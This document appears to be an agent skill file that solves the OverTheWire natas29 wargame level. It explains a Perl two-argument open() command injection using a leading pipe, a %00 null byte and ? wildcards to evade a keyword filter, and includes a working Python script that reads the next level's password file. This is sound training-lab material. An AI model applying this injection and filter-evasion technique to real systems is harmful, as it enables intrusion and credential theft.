---
name: natas-29
description: Use when solving OverTheWire natas29 — given natas29 credentials, exploit the Perl index.pl open(FD,"$f.txt") command injection (leading-pipe payload, %00 null byte to drop .txt, ? wildcards to dodge the "natas" filter) to cat /etc/natas_webpass/natas30, reading the password from the page tail.
---

# natas-29

## Weakness
`index.pl` is a Perl CGI that reads a `file` parameter and runs the **2-argument**
`open(FD, "$f.txt")`. In Perl's 2-arg `open`, a string beginning with `|` is executed
as a shell command (a write pipe). The appended `.txt` is removed by sending a `%00`
null byte. Input matching `/natas/` is rejected ("meeeeeep!"), so the target path is
globbed with `?` (`n?tas`) to avoid the literal word.

Because the injected command uses a **leading** pipe (write handle), its stdout is not
captured by the `while(<FD>)` loop — it prints directly to the CGI's stdout, which lands
**after the `</html>`** tag. The CGI runs as natas29 and can read
`/etc/natas_webpass/natas30`.

Source (recovered via `|cat index.pl ...%00`):
```perl
if(param('file')){
  $f=param('file');
  if($f=~/natas/){ print "meeeeeep!<br>"; }
  else{
    open(FD, "$f.txt");
    print "<pre>";
    while (<FD>){ print CGI::escapeHTML($_); }
    print "</pre>";
  }
}
```

## Solve
```
python3 solve.py <natas29_password>
```

`solve.py` requests `index.pl?file=|cat /etc/n?tas_webpass/n?tas30 %00`, reads the text
after `</html>`, and prints the 32-char natas30 password (falling back to
`more`/`head`/`tail` if `cat` is unavailable).

```python
#!/usr/bin/env python3
import sys, re, urllib.request, base64
PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas29_password>")
AUTH = base64.b64encode(f'natas29:{PW}'.encode()).decode()
BASE = 'http://natas29.natas.labs.overthewire.org/index.pl?file='

def run(enc_payload):
    req = urllib.request.Request(BASE + enc_payload)
    req.add_header('Authorization', 'Basic ' + AUTH)
    for _ in range(8):
        try:
            html = urllib.request.urlopen(req, timeout=10).read().decode(errors='replace')
            return html.split('</html>', 1)[1] if '</html>' in html else html
        except Exception:
            pass
    return ''

for cmd in ('cat', 'more', 'head', 'tail'):
    payload = '|' + cmd + '%20/etc/n%3Ftas_webpass/n%3Ftas30%20%00'   # '?' globs past /natas/ filter; %00 drops .txt
    out = run(payload)
    m = re.search(r'\b([a-zA-Z0-9]{32})\b', out)
    if m:
        print(m.group(1)); break
else:
    print('NOT FOUND')
```

## Notes
- Must run from a host that can reach `*.natas.labs.overthewire.org` (the user's desktop x1c, not the box).
- The `%00` must reach the server literally (build the URL by hand; do not let a urlencoder re-encode it).
- Output appears after `</html>` because a leading-pipe `open` is a write handle; the command's stdout goes straight to the CGI's stdout.
- Derives the password live; nothing is hardcoded.
